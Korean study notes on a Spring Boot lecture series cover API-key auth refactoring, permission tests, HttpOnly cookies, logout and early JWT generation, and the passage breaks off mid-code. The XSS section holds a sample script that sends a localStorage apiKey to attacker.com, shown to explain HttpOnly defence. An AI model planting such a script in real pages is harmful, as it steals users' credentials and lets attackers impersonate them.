| 프록시 때문에 본인인데도 equals가 false | 27강: `BaseEntity.equals`를 `instanceof` + `getId()`로 |
| 댓글 작성자가 user1 고정 | 29강: 인증된 회원을 작성자로 |
| 인증 코드가 6군데 복사되어 있다 | 31~33강: `@RequestScope` 빈 `Rq.getActor()` |

| 메서드 | URL | 인증 | 인가 |
|---|---|---|---|
| POST | `/api/v1/posts` | O | - |
| PUT | `/api/v1/posts/{id}` | O | 글 작성자만 |
| DELETE | `/api/v1/posts/{id}` | O | 글 작성자만 |
| POST | `/api/v1/posts/{postId}/comments` | O | - |
| PUT | `/api/v1/posts/{postId}/comments/{id}` | O | 댓글 작성자만 |
| DELETE | `/api/v1/posts/{postId}/comments/{id}` | O | 댓글 작성자만 |

---

## 35강: Rq에서 @RequestScope 빼기

### 커밋: Rq에서 @RequestScope 제거

```java
@Component
// @RequestScope   ← 삭제
@RequiredArgsConstructor
public class Rq {
    private final MemberService memberService;
    private final HttpServletRequest req;
    ...
}
```

- **빼도 되는 이유**: `Rq`가 들고 있는 `HttpServletRequest req`는 스프링이 넣어 주는 **프록시**입니다. 이 프록시는 호출될 때마다 "지금 처리 중인 요청"으로 연결해 줍니다(32강 그림과 같은 원리).
- 그래서 `Rq` 자신은 싱글톤이어도 `req.getHeader(...)`는 항상 현재 요청의 헤더를 읽습니다.
- `Rq`에는 요청별로 바뀌는 **필드(상태)가 없으므로** 싱글톤이어도 요청끼리 섞이지 않습니다.

---

## 36강: 권한 체크를 엔티티로

### 커밋: 글, 댓글 권한 체크 로직을 엔티티로 이동

```java
// Post.java (PostComment도 같은 구조)
public void checkActorCanModify(Member actor) {
    if (!author.equals(actor))
        throw new ServiceException("403-1", "글 수정 권한이 없습니다.");
}

public void checkActorCanDelete(Member actor) {
    if (!author.equals(actor))
        throw new ServiceException("403-2", "글 삭제 권한이 없습니다.");
}
```

```java
// 컨트롤러: 전
if (!actor.equals(post.getAuthor()))
    throw new ServiceException("403-1", "글 수정 권한이 없습니다.");

// 컨트롤러: 후
post.checkActorCanModify(actor);
```

- **왜 엔티티로**: "작성자만 수정할 수 있다"는 **글이 가진 규칙**입니다. 글 객체에게 "이 사람이 너를 수정해도 되니?"라고 묻는 게 자연스럽고, 수정을 어디서 하든 같은 규칙을 씁니다.
- 삭제는 `403-2`로 코드를 구분했습니다. (이전에는 삭제도 403-1이었음)

---

## 37~39강: 인증·권한 테스트 보강

### 커밋: 인증 정보 없이 글 작성 시 401 응답 및 테스트 추가 (37강)

`Rq.getActor()`에서 헤더가 없을 때 메시지를 사용자 친화적으로 바꿉니다.

```java
throw new ServiceException("401-1", "로그인 후 이용해주세요.");   // "Authorization 헤더가 존재하지 않습니다." → 변경
```

테스트 `글 쓰기, without authorization header`: 헤더 없이 글 작성 → **401**, `401-1`, `로그인 후 이용해주세요.`

### 38~39강 커밋들: 실패 케이스 테스트

| 커밋 | 테스트 | 기대 결과 |
|---|---|---|
| 038 | 글 쓰기, with wrong authorization header (`Bearer wrong-api-key`) | 401-3 "API 키가 유효하지 않습니다." |
| 038-2 | 글 수정, without permission (user3이 남의 글 수정) | 403-1 |
| 038-3 | 글 삭제, without permission | 403-2 |
| 039 | 댓글 수정, without permission | 403-1 |
| 039-2 | 댓글 삭제, without permission | 403-2 |

038-2에서 권한 오류 메시지에 **몇 번 글/댓글인지** 들어가도록 바꿨습니다.

```java
throw new ServiceException("403-1", "%d번 글 수정 권한이 없습니다.".formatted(getId()));
```

- **성공 케이스만 테스트하면 안 되는 이유**: 인증·인가 코드는 "막아야 할 때 막는지"가 핵심입니다. 실패 테스트가 없으면 누군가 권한 체크를 실수로 지워도 모든 테스트가 통과합니다.

---

## 40강: 내 정보 API

### 커밋: 내 정보 API 테스트 케이스 추가 / 내 정보 API 구현

```java
@GetMapping("/me")
@Transactional(readOnly = true)
public RsData<MemberDto> me() {
    Member actor = rq.getActor();     // 33강의 Rq 덕분에 한 줄로 "나"를 얻음

    return new RsData<>(
            "200-1",
            "%s님의 정보입니다.".formatted(actor.getName()),
            new MemberDto(actor)
    );
}
```

| 상황 | 응답 |
|---|---|
| 로그인 안 함 (apiKey 없음) | **401** `401-1` "로그인 후 이용해주세요." |
| 로그인 함 | **200** `200-1` "관리자님의 정보입니다." + `{id, createDate, modifyDate, name}` |

- 프론트엔드는 이 API로 "지금 로그인한 사람이 누구인지"를 화면에 표시합니다.

---

## 41~47강: 로컬 스토리지, XSS, 쿠키, HttpOnly

코드 변경이 없는 강의라 커밋하지 않았습니다. **2부(HttpOnly 쿠키)** 의 이유를 설명하는 부분입니다.

### 41강: apiKey를 브라우저 어디에 저장하나

| 저장 위치 | 새로고침·재시작 후 |
|---|---|
| 일반 JS 변수 | 사라짐 (다시 로그인해야 함) |
| 로컬 스토리지 (`localStorage.setItem`) | 남아 있음 (개발자 도구 → 애플리케이션 → 로컬 스토리지에서 확인) |

로컬 스토리지 방식은 요청마다 **직접** 헤더에 넣어야 합니다.

```js
const apiKey = localStorage.getItem("apiKey");
const response = await fetch("http://localhost:8080/api/v1/posts/1", {
    headers: { Authorization: `Bearer ${apiKey}` }
});
```

### 42~43강: XSS 공격

- **XSS(Cross Site Scripting)**: 게시글 본문 같은 곳에 `<script>`를 심어서, 그 글을 보는 **다른 사람 브라우저**에서 실행시키는 공격.
- 타임리프 `th:text`, 리액트 `{content}`는 기본으로 막아 줍니다(HTML 이스케이프). `th:utext`, `dangerouslySetInnerHTML`은 안 막습니다.
- 글에 굵은 글씨·이미지·스타일을 허용하려고 이스케이프를 끄면, 필터링에 허점이 하나만 있어도 뚫립니다.

```html
<script>
  const apiKey = localStorage.getItem('apiKey');   // JS로 꺼낼 수 있으니
  if (apiKey) new Image().src = `https://attacker.com/steal?apiKey=${apiKey}`;   // 해커 서버로 전송
</script>
```

43강 시나리오: 해커가 5번 글에 이 스크립트를 심음 → 로그인 안 한 11번 회원은 apiKey가 없어서 피해 없음 → 로그인한 1, 7, 9번 회원이 글을 보는 순간 apiKey가 해커에게 전송 → **해커가 1, 7, 9번 회원을 사칭**.

### 44~45강: 쿠키는 자동으로 전송된다

| 구분 | 쿠키 | 로컬 스토리지 |
|---|---|---|
| 프론트에서 조작 | 가능 (**HttpOnly면 불가**) | 가능 |
| 백엔드에서 조작 | 가능 (`Set-Cookie` 헤더) | 불가 |
| 요청 시 자동 전송 | **자동** (`Cookie` 헤더) | 직접 넣어야 함 |
| 용량 | 4KB | 5~10MB |

```js
// 쿠키 방식: 헤더를 직접 안 넣어도 브라우저가 Cookie 헤더에 알아서 실어 보냄
const response = await fetch("http://localhost:8080/api/v1/posts/1", {
  credentials: "include",   // 프론트와 백 도메인이 다를 때도 쿠키를 보내도록
});
```

45강 실습: 쿠키를 설정한 뒤 일반 form 전송이든 fetch든 요청 헤더에 `Cookie: ...; myCookie=hello`가 자동으로 붙습니다.

### 46강: HttpOnly 쿠키

- `HttpOnly` 옵션을 붙인 쿠키는 **자바스크립트로 읽을 수 없습니다.** (`document.cookie`에 안 보임)
- 그래도 브라우저는 요청할 때 자동으로 서버에 보냅니다.
- 따라서 XSS 스크립트가 실행돼도 apiKey를 꺼내 갈 수 없습니다.

> **HttpOnly 쿠키 = 로컬 스토리지의 영속성 + 자동 전송 + XSS 방어**

### 47강: 헤더와 쿠키 둘 다 받자

| 환경 | 인증 정보 전달 방법 | 이유 |
|---|---|---|
| 웹 (브라우저) | 쿠키 | 자동 전송, HttpOnly로 안전 |
| 앱 (모바일·데스크톱) | `Authorization` 헤더 | 브라우저가 아니라 쿠키가 잘 동작하지 않음 |

→ 서버는 **둘 다** 받을 수 있게 만듭니다 (51강).

---

## 48~50강: 로그인 시 apiKey 쿠키 발급

### 커밋: 로그인 시 apiKey 쿠키 생성 테스트 케이스 추가 / 로그인 시 apiKey 쿠키 생성 (48강)

처음에는 컨트롤러에서 직접 만듭니다.

```java
public RsData<MemberLoginResBody> login(
        @RequestBody @Valid MemberLoginReqBody reqBody,
        HttpServletResponse response                        // 응답 객체를 받아서
) {
    ...
    response.addCookie(new Cookie("apiKey", member.getApiKey()));   // Set-Cookie 헤더 추가
```

- 요청마다 `HttpServletRequest`(받은 편지)와 `HttpServletResponse`(보낼 편지)가 한 쌍씩 만들어집니다. 쿠키를 굽는 것은 **보낼 편지**에 적는 일입니다.

### 커밋: 쿠키 생성 코드를 Rq로 이동 (48강)

```java
// Rq
private final HttpServletResponse resp;

public void setCookie(String name, String value) {
    Cookie cookie = new Cookie(name, value);
    resp.addCookie(cookie);
}

// 컨트롤러
rq.setCookie("apiKey", member.getApiKey());
```

### 커밋: 쿠키 path, httpOnly 설정 테스트 케이스 추가 / 쿠키 생성 시 path, httpOnly 설정 (49강)

```java
public void setCookie(String name, String value) {
    Cookie cookie = new Cookie(name, value);
    cookie.setPath("/");          // 사이트 모든 경로의 요청에 쿠키를 보냄
    cookie.setHttpOnly(true);     // JS에서 못 읽음 (XSS 방어)

    resp.addCookie(cookie);
}
```

- `path`를 안 정하면 쿠키를 만든 요청 경로(`/api/v1/members`) 아래에서만 전송됩니다. `/api/v1/posts` 요청에는 안 실립니다.
- Postman 로그인 응답 → **Headers** 탭에 `Set-Cookie: apiKey=...`가 보이고, **Cookies** 탭에서 생성된 쿠키를 확인할 수 있습니다.

### 50강: 이후 모든 요청에 쿠키가 동행 (커밋 없음)

로그인 후 아무 요청(예: 글 단건 조회)의 Headers를 보면 `Cookie: apiKey=...`가 **자동으로** 들어가 있습니다.

---

## 51~52강: 쿠키로도 인증, getActor 리팩토링

### 커밋: 쿠키로 인증하는 테스트 케이스 추가 / Authorization 헤더가 없으면 쿠키의 apiKey로 인증 (51강)

테스트 `내 정보, with apiKey Cookie`: 헤더 없이 `.cookie(new Cookie("apiKey", actorApiKey))`만 보내도 200.

### 커밋 3개: getActor 리팩토링 (52강)

| 커밋 | 내용 |
|---|---|
| 052 | `req.getCookies() == null ? ... : ...` 삼항 연산자 → `Optional.ofNullable(...).orElse(new Cookie[0])` |
| 052-2 | 쿠키 찾는 코드를 `getCookieValue(name, defaultValue)`로 분리 |
| 052-3 | 헤더 읽는 코드를 `getHeader(name, defaultValue)`로 분리 |

최종 `Rq`

```java
@Component
@RequiredArgsConstructor
public class Rq {
    private final MemberService memberService;
    private final HttpServletRequest req;
    private final HttpServletResponse resp;

    public Member getActor() {
        String apiKey;

        String headerAuthorization = getHeader("Authorization", "");

        if (!headerAuthorization.isBlank()) {                       // 1순위: Authorization 헤더 (앱)
            if (!headerAuthorization.startsWith("Bearer "))
                throw new ServiceException("401-2", "Authorization 헤더가 Bearer 형식이 아닙니다.");

            apiKey = headerAuthorization.substring("Bearer ".length()).trim();
        } else {                                                    // 2순위: apiKey 쿠키 (웹)
            apiKey = getCookieValue("apiKey", "");
        }

        if (apiKey.isBlank())
            throw new ServiceException("401-1", "로그인 후 이용해주세요.");

        return memberService
                .findByApiKey(apiKey)
                .orElseThrow(() -> new ServiceException("401-3", "API 키가 유효하지 않습니다."));
    }

    private String getHeader(String name, String defaultValue) {
        return Optional
                .ofNullable(req.getHeader(name))          // 헤더가 없으면 null
                .filter(headerValue -> !headerValue.isBlank())
                .orElse(defaultValue);
    }

    private String getCookieValue(String name, String defaultValue) {
        return Arrays.stream(Optional.ofNullable(req.getCookies()).orElse(new Cookie[0]))   // 쿠키가 하나도 없으면 null → 빈 배열
                .filter(cookie -> name.equals(cookie.getName()))
                .map(Cookie::getValue)
                .filter(value -> value != null && !value.isBlank())
                .findFirst()
                .orElse(defaultValue);
    }

    public void setCookie(String name, String value) { ... }
}
```

- **`req.getCookies()`는 쿠키가 하나도 없으면 빈 배열이 아니라 `null`** 을 돌려줍니다. 그대로 `Arrays.stream`에 넣으면 NPE가 나므로 `Optional`로 빈 배열로 바꿉니다.
- `getActor()`가 "어디서 apiKey를 찾는지"만 읽히도록 세부 작업을 `getHeader`, `getCookieValue`로 분리했습니다.

---

## 35~52강 정리

| 문제 | 해결 |
|---|---|
| `Rq`가 꼭 요청마다 만들어져야 하나? | 35강: 상태가 없고 `req`가 프록시라 싱글톤이어도 됨 |
| 권한 규칙이 컨트롤러에 흩어져 있다 | 36강: `post.checkActorCanModify(actor)` 등 엔티티 메서드 |
| 실패 케이스가 검증되지 않는다 | 37~39강: 401, 403 테스트 추가 |
| 프론트가 "나"를 알 방법이 없다 | 40강: `GET /api/v1/members/me` |
| 로컬 스토리지의 apiKey는 XSS로 탈취된다 | 41~47강: HttpOnly 쿠키가 답 |
| 웹에서 매번 헤더를 넣기 번거롭다 | 48~50강: 로그인 시 `Set-Cookie`, 이후 자동 전송 |
| 앱은 쿠키를 못 쓴다 | 51강: 헤더 우선, 없으면 쿠키 |
| `getActor`가 길고 null 처리가 지저분하다 | 52강: `Optional`, `getHeader`, `getCookieValue` |

| 인증 실패 코드 | 상황 |
|---|---|
| 401-1 | 헤더도 쿠키도 없음 → "로그인 후 이용해주세요." |
| 401-2 | `Authorization` 헤더가 `Bearer `로 시작하지 않음 |
| 401-3 | 없는 apiKey |
| 403-1 / 403-2 | 수정 / 삭제 권한 없음 |

---

# 3부 앞부분: 개발 편의, 로그아웃, 그리고 JWT

## 53~54강: 개발용 apiKey를 username으로 고정

### 왜 하나

apiKey는 회원가입 때 `UUID.randomUUID()`로 만들어집니다. 그래서 DB를 지우고 서버를 다시 켤 때마다 키가 바뀌고, Postman이나 테스트에 넣을 키를 매번 H2 콘솔에서 다시 복사해야 합니다.
→ **샘플 회원 5명만큼은 apiKey를 username과 똑같이** 만들어 둡니다. user1의 apiKey는 그냥 `user1`이 됩니다.

### 커밋: Member에 modifyApiKey 추가, 초기 회원 apiKey를 username으로 설정 (53강)

`src/main/java/com/back/domain/member/member/entity/Member.java`

```java
public void modifyApiKey(String apiKey) {   // ★ apiKey를 바꾸는 메서드 (세터 대신 의도가 드러나는 이름)
    this.apiKey = apiKey;
}
```

`src/main/java/com/back/global/initData/BaseInitData.java`

```java
@Transactional
public void work1() {
    if (memberService.count() > 0) return;

    Member memberSystem = memberService.join("system", "1234", "시스템");   // ★ join이 돌려준 회원을 받아서
    memberSystem.modifyApiKey(memberSystem.getUsername());                   // ★ apiKey = "system"

    Member memberAdmin = memberService.join("admin", "1234", "관리자");
    memberAdmin.modifyApiKey(memberAdmin.getUsername());                     // ★ apiKey = "admin"
    ...  // user1, user2, user3 도 같은 방식
}
```

- `save`를 다시 부르지 않아도 됩니다. `@Transactional` 안에서 엔티티 값을 바꾸면 트랜잭션이 끝날 때 **변경 감지(dirty checking)** 로 UPDATE가 나갑니다.
- 이제 Postman이나 테스트에서 `Authorization: Bearer user1`만 쓰면 user1로 인증됩니다.

### 커밋: AppConfig 추가, 운영 환경이 아닐 때만 apiKey를 username으로 설정 (54강)

apiKey가 `user1`인 건 **운영 서버에서는 대형 사고**입니다. 아이디만 알면 누구나 그 사람으로 인증되기 때문입니다.
→ 이 작업은 **운영(prod) 모드가 아닐 때만** 하도록 막습니다.

`src/main/java/com/back/global/app/AppConfig.java` (신규)

```java
package com.back.global.app;

import org.springframework.context.annotation.Configuration;
import org.springframework.core.env.Environment;

@Configuration
public class AppConfig {
    private static Environment environment;              // ★ static 필드

    public AppConfig(Environment environment) {          // ★ 생성자로 받은 걸 static 필드에 저장
        AppConfig.environment = environment;
    }

    public static boolean isDev() {
        return environment.matchesProfiles("dev");       // ★ 현재 활성 프로필이 dev인가
    }

    public static boolean isTest() {
        return !environment.matchesProfiles("test");
    }

    public static boolean isProd() {
        return environment.matchesProfiles("prod");
    }

    public static boolean isNotProd() {
        return !isProd();
    }
}
```

`BaseInitData`

```java
Member memberSystem = memberService.join("system", "1234", "시스템");
if (AppConfig.isNotProd()) memberSystem.modifyApiKey(memberSystem.getUsername());   // ★ 운영이 아닐 때만
```

- `Environment`는 스프링이 가진 환경 정보입니다. `application.yaml`의 `spring.profiles.active: dev`, 테스트의 `@ActiveProfiles("test")` 같은 **활성 프로필**을 알려 줍니다.
- 메서드를 `static`으로 만든 이유 (강의 설명):
  - **편의성**: 다른 클래스에서 `Environment`를 주입받을 필요 없이 `AppConfig.isDev()`로 바로 호출할 수 있습니다.
  - **가독성**: `if (AppConfig.isDev())`가 `if (environment.matchesProfiles("dev"))`보다 읽기 쉽습니다.

> 강사 코드 그대로 옮겼기 때문에 두 군데가 눈에 띕니다.
> - `isTest()`에 `!`가 붙어 있어서 이름과 반대로 동작합니다. 아직 쓰는 곳은 없습니다.
> - `BaseInitData`의 admin, user1~3은 조건 없는 `modifyApiKey` 줄이 남아 있어서 운영에서도 바뀝니다. 조건 있는 줄만 남기는 게 의도에 맞습니다.

### 커밋: AppConfig의 Environment 주입을 setter 방식으로 변경 (54강)

```java
@Configuration
public class AppConfig {
    private static Environment environment;

    @Autowired                                               // ★ 스프링이 빈을 만들 때 이 메서드를 호출
    public void setEnvironment(Environment environment) {   // ★ static을 붙이면 안 됨 (스프링은 인스턴스 메서드만 호출)
        AppConfig.environment = environment;
    }
    ...
}
```

**static 필드에 의존성 주입 받는 방법**

| 방법 | 방법 설명 | 롬복 |
|---|---|---|
| 생성자 주입 | 생성자 파라미터로 받아서 static 필드에 대입 | `@RequiredArgsConstructor` 못 씀 (final 인스턴스 필드만 대상) |
| setter 주입 | `@Autowired`를 붙인 **non-static** setter에서 static 필드에 대입 | 못 씀, 직접 작성 |

- `@Autowired`를 static 필드에 바로 붙이면 스프링이 무시합니다. 그래서 위 두 가지 우회 방법을 씁니다.

---

## 55강: 로그아웃

### 핵심: HttpOnly 쿠키는 백엔드만 지울 수 있다

`apiKey` 쿠키는 HttpOnly라서 프론트의 JS가 `document.cookie`로 지울 수 없습니다. 그래서 **로그아웃 = 서버에 요청 → 서버가 "이 쿠키 지워" 응답**입니다.

쿠키를 지우는 방법: 같은 이름, 같은 `path`로 **`Max-Age=0`** 쿠키를 다시 내려 보내면 브라우저가 바로 지웁니다.

### 커밋: 로그아웃 테스트 케이스 추가

`ApiV1MemberControllerTest`

```java
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.*;   // ★ get, post 따로 → * (delete 추가 위해)

@Test
@DisplayName("로그아웃")
void t6() throws Exception {
    ResultActions resultActions = mvc
            .perform(
                    delete("/api/v1/members/logout")                  // ★ DELETE 메서드
            )
            .andDo(print());

    resultActions
            .andExpect(handler().handlerType(ApiV1MemberController.class))
            .andExpect(handler().methodName("logout"))
            .andExpect(status().isOk())
            .andExpect(jsonPath("$.resultCode").value("200-1"))
            .andExpect(jsonPath("$.msg").value("로그아웃 되었습니다."))
            .andExpect(result -> {
                Cookie apiKeyCookie = result.getResponse().getCookie("apiKey");
                assertThat(apiKeyCookie.getValue()).isEmpty();        // ★ 값은 비어 있고
                assertThat(apiKeyCookie.getMaxAge()).isEqualTo(0);    // ★ 수명 0 → 브라우저가 삭제
                assertThat(apiKeyCookie.getPath()).isEqualTo("/");    // ★ 만들 때와 같은 path여야 같은 쿠키로 인식
                assertThat(apiKeyCookie.isHttpOnly()).isTrue();
            });
}
```

### 커밋: 로그아웃 기능 구현

`ApiV1MemberController`

```java
@DeleteMapping("/logout")                 // ★ 로그인 "상태"를 지운다는 의미로 DELETE
public RsData<Void> logout() {
    rq.deleteCookie("apiKey");            // ★

    return new RsData<>(
            "200-1",
            "로그아웃 되었습니다."
    );
}
```

`Rq`

```java
public void deleteCookie(String name) {
    Cookie cookie = new Cookie(name, "");
    cookie.setPath("/");
    cookie.setHttpOnly(true);
    cookie.setMaxAge(0);                  // ★ 핵심

    resp.addCookie(cookie);
}
```

- 컨트롤러에서 안 쓰게 된 `Cookie`, `HttpServletResponse` import도 정리했습니다.

**Postman으로 확인**

- 로그아웃 요청 → 응답 **Headers** 탭에 `Set-Cookie: apiKey=; Max-Age=0; Expires=Thu, 01 Jan 1970 00:00:10 GMT; Path=/; HttpOnly`
  - `Expires`가 1970년(과거)이라 브라우저 입장에서는 "이미 만료된 쿠키"입니다.
- 요청 화면 오른쪽 **Cookies** 버튼 → `localhost 0 cookies`
- 헤더 방식으로 쓰는 Postman 콜렉션 변수 `apiKey`도 비우려면, 로그아웃 요청 **Scripts → After response**에 `pm.collectionVariables.set("apiKey", "");`를 넣습니다.

---

## 56~57강: Swagger 문서에서 로그인

### 56강: 쿠키라서 Swagger에서도 그냥 된다 (커밋 없음)

`http://localhost:8080/swagger-ui/index.html` + 크롬 개발자도구 **애플리케이션 → 쿠키 → http://localhost:8080**

1. 처음: `apiKey` 쿠키 없음
2. `POST /api/v1/members/login` 실행 (`user2` / `1234`) → `apiKey = user2` 쿠키 생김 (HttpOnly 체크)
3. `POST /api/v1/posts` 실행 → **201**, 작성자 `유저2`. 헤더를 안 넣었는데도 쿠키가 따라가서 인증됨
4. `DELETE /api/v1/members/logout` 실행 → `apiKey` 쿠키 사라짐

### 커밋: OpenAPI 문서에 Bearer 인증 SecurityScheme 추가 (57강)

쿠키 말고 **헤더 방식**도 Swagger에서 테스트하고 싶을 때 씁니다.

`src/main/java/com/back/global/springDoc/SpringDocConfig.java`

```java
@SecurityScheme(
        name = "bearerAuth",                 // ★ 이 인증 방식의 이름 (아래에서 이 이름으로 참조)
        type = SecuritySchemeType.HTTP,
        bearerFormat = "JWT",
        scheme = "bearer"                    // ★ Authorization: Bearer <입력값>
)
public class SpringDocConfig {
```

- 문서 오른쪽 위에 **Authorize** 버튼이 생깁니다. 여기에 키를 입력합니다.

### 커밋: 컨트롤러에 SecurityRequirement 적용 (57강)

```java
@Tag(name = "ApiV1PostController", description = "API 글 컨트롤러")
@SecurityRequirement(name = "bearerAuth")    // ★ 이 컨트롤러 API들은 Authorize에 입력한 값을 헤더에 실어 보냄
public class ApiV1PostController {
```

- 회원, 글, 댓글 컨트롤러 3개에 붙였습니다.
- `@SecurityScheme`은 "이런 인증 방식이 있다"는 선언이고, `@SecurityRequirement`는 "이 API는 그 방식을 쓴다"는 연결입니다. 둘 다 있어야 요청에 헤더가 붙습니다.

---

## 58~59강: 쿠키 삭제 리팩토링, 쿠키 만료

### 58강: 글쓰기에서 인증이 처리되는 흐름 (커밋 없음)

```
로그인 → 서버가 Set-Cookie: apiKey=...
     ↓
글 작성 요청 → 브라우저가 Cookie: apiKey=... 자동 첨부 (앱이면 Authorization 헤더)
     ↓
컨트롤러 → rq.getActor() → 헤더 or 쿠키에서 apiKey → DB 조회 → Member
     ↓
postService.write(actor, ...)
```

### 커밋: deleteCookie가 setCookie를 재사용하도록 변경 (59강)

`Rq`

```java
public void setCookie(String name, String value) {
    if (value == null) value = "";                // ★ null 이 오면 빈 문자열로

    Cookie cookie = new Cookie(name, value);
    cookie.setPath("/");
    cookie.setHttpOnly(true);

    // 값이 없다면 해당 쿠키변수를 삭제하라는 뜻
    if (value.isBlank()) {
        cookie.setMaxAge(0);                      // ★ 빈 값 = 삭제
    }

    resp.addCookie(cookie);
}

public void deleteCookie(String name) {
    setCookie(name, null);                        // ★ 중복 코드 제거: 삭제 = 빈 값으로 set
}
```

- 쿠키를 만드는 규칙(`path`, `httpOnly`)이 `setCookie` 한 곳에만 있으니 나중에 `Secure`, `SameSite` 같은 옵션을 추가해도 한 곳만 고치면 됩니다.

### 쿠키 만료 두 종류

| 종류 | 만드는 법 | 언제 사라지나 | 예 |
|---|---|---|---|
| 세션 쿠키 | `Max-Age` / `Expires` 안 줌 | 브라우저 창이 모두 닫힐 때 | 자동로그인 없는 로그인 |
| 영구 쿠키 | `Max-Age=86400` 처럼 지정 | 지정한 시간이 지날 때 (껐다 켜도 유지) | 자동로그인, 장바구니 |

지금 `apiKey` 쿠키는 만료를 안 정했으니 **세션 쿠키**입니다.

---

## 60~63강: 왜 액세스 토큰(JWT)인가

### 61~62강: 지금 구조의 문제

인증이 필요한 요청마다 이 쿼리가 실행됩니다.

```sql
SELECT * FROM member WHERE api_key = ?
```

apiKey는 그냥 랜덤 문자열이라 **진짜인지 알려면 DB에 물어보는 수밖에 없습니다.** 나쁜 건 아니지만, 요청이 많아지면 인증만으로 DB가 바빠집니다.

글 작성 한 번에 나가는 SQL (67강)

| 방식 | SQL |
|---|---|
| apiKey | SELECT (회원 조회) + INSERT (글 저장) = **2번** |
| accessToken (최종 목표) | INSERT = **1번** |

### 63강: 위조지폐 비유

| | 방법 | 우리 코드 |
|---|---|---|
| 방법 1 (느림) | 일련번호를 한국은행 DB에 조회 | **apiKey** |
| 방법 2 (빠름) | 위조지폐 전문가가 지폐 자체의 상태를 확인 | **accessToken** |

### 63강: JWT가 필요한 이유 3단계

| 단계 | 토큰에 담은 것 | 장점 | 단점 |
|---|---|---|---|
| 1 | `{id: 1}` | | 정보가 부족해서 결국 **SELECT 필요** |
| 2 | `{id: 1, username: "admin", name: "홍", roles: ["ADMIN"]}` | 정보가 충분해서 **SELECT 불필요** | **조작됐는지 알 방법이 없다** |
| 3 | JWT = JSON + **서명** | 조작 여부를 바로 확인 | 시크릿 키가 유출되면 안 됨 |

2단계의 위험을 예로 들면, 토큰이 그냥 `3, user1, 유저1`이면 누구나 `1, admin, 관리자`로 고쳐서 보낼 수 있습니다. 서버는 DB를 안 보니 관리자로 믿어 버립니다.

3단계에서는 서버만 아는 **시크릿 키**로 서명을 붙입니다. 내용을 한 글자라도 바꾸면 서명이 맞지 않아서 위조가 드러납니다.

- 편지 = JSON
- 밀랍 인장 = 시크릿 키로 만든 서명

### 60강: 액세스 토큰 vs 리프레시 토큰

| 구분 | 액세스 토큰 | 리프레시 토큰 |
|---|---|---|
| 수명 | 짧음 (15분~1시간) | 김 (원하는 만큼) |
| 폐기 가능 | **불가능** (JWT 특성상) | 가능 (서버에서 삭제) |
| 저장 위치 | 클라이언트 | 클라이언트 / 서버 |
| 용도 | API 요청 인증 | 새 액세스 토큰 발급 (이걸로도 인증 가능) |
| 서버 부하 | 없음 (Stateless) | 있음 (DB 조회) |

→ 지금의 **apiKey는 리프레시 토큰 역할**로 계속 쓰고, 새로 **JWT 액세스 토큰**을 추가합니다.

---

## 64~66강: JWT 만들기

### JWT 생성에 필요한 것

| 재료 | 설명 |
|---|---|
| 서명키 (SecretKey) | 서버만 아는 비밀 문자열로 만든 키 |
| 서명 알고리즘 | HS256, HS512 등 (jjwt가 키 길이를 보고 골라 줌) |
| 클레임 (Claims) | 토큰에 담을 데이터. 예: `{name="Paul", age=23}` |
| 생성 시간 `iat` | Issued At |
| 만료 시간 `exp` | Expiration Time |

### 커밋: jjwt 라이브러리 추가, AuthTokenService 및 테스트 추가 (64강)

`build.gradle.kts`

```kotlin
implementation("io.jsonwebtoken:jjwt-api:0.13.0")       // ★ 우리 코드가 직접 쓰는 API
runtimeOnly("io.jsonwebtoken:jjwt-impl:0.13.0")         // ★ 실제 구현 (실행 시에만 필요)
runtimeOnly("io.jsonwebtoken:jjwt-jackson:0.13.0")      // ★ JSON 직렬화를 Jackson으로
```

`src/main/java/com/back/domain/member/member/service/AuthTokenService.java` (신규, 빈 껍데기)

```java
@Service
public class AuthTokenService {
}
```

`src/test/java/com/back/domain/member/member/service/AuthTokenServiceTest.java` (신규)

```java
@SpringBootTest
@ActiveProfiles("test")
@Transactional
public class AuthTokenServiceTest {
    @Autowired
    private AuthTokenService authTokenService;

    @Test
    @DisplayName("authTokenService 서비스가 존재한다.")
    void t1() {
        assertThat(authTokenService).isNotNull();          // ★ 빈으로 잘 등록됐는지만 확인
    }
}
```

### 커밋: jjwt로 JWT 생성 테스트 추가 (65강)

```java
@Test
@DisplayName("jjwt 최신 방식으로 JWT 생성, {name=\"Paul\", age=23}")
void t2() {
    // 토큰 만료기간: 1년
    long expireMillis = 1000L * 60 * 60 * 24 * 365;

    byte[] keyBytes = "abcdefghijklmnopqrstuvwxyz1234567890abcdefghijklmnopqrstuvwxyz1234567890".getBytes(StandardCharsets.UTF_8);
    SecretKey secretKey = Keys.hmacShaKeyFor(keyBytes);    // ★ 문자열 → HMAC 서명키

    // 발행 시간과 만료 시간 설정
    Date issuedAt = new Date();
    Date expiration = new Date(issuedAt.getTime() + expireMillis);

    String jwt = Jwts.builder()
            .claims(Map.of("name", "Paul", "age", 23)) // 내용
            .issuedAt(issuedAt)                         // 생성날짜
            .expiration(expiration)                     // 만료날짜
            .signWith(secretKey)                        // 키 서명
            .compact();                                 // ★ 최종 문자열로

    assertThat(jwt).isNotBlank();

    System.out.println("jwt = " + jwt);
}
```

- `Keys.hmacShaKeyFor`는 키가 너무 짧으면(256비트 미만) 예외를 던집니다. 그래서 시크릿 문자열이 깁니다.

**jwt.io에서 확인 (65강)**

출력된 jwt를 `https://jwt.io` 의 Encoded Token에 붙이면:

- Decoded Header: `{"alg": "HS512"}`
- Decoded Payload: `{"age": 23, "name": "Paul", "iat": ..., "exp": ...}`
- Secret 칸에 같은 시크릿을 넣으면 **Valid secret** → 이 키로 서명됐고 조작되지 않았다는 뜻

생긴 모양은 `xxxxx.yyyyy.zzzzz`, 즉 **헤더.페이로드.서명** 세 덩어리입니다.

> **JWT는 암호화가 아니라 인코딩(Base64)입니다.**
> 시크릿 키 없이도 누구나 내용을 읽을 수 있습니다. 그래서 비밀번호 같은 민감 정보는 절대 넣으면 안 됩니다.
> JWT는 "내용을 숨기는 것"이 아니라 **"이 내용은 서버가 발급한 그대로다"를 증명하는 것**입니다.

### 커밋: Ut.jwt.toString으로 JWT 생성 유틸 추가 (66강)

`src/main/java/com/back/standard/util/Ut.java` (신규)

```java
package com.back.standard.util;

import io.jsonwebtoken.Claims;
import io.jsonwebtoken.ClaimsBuilder;
import io.jsonwebtoken.Jwts;
import io.jsonwebtoken.security.Keys;

import java.security.Key;
import java.util.Date;
import java.util.Map;

public class Ut {
    public static class jwt {                     // ★ Ut.jwt.xxx() 처럼 부르려고 static 중첩 클래스
        public static String toString(String secret, int expireSeconds, Map<String, Object> body) {
            ClaimsBuilder claimsBuilder = Jwts.claims();

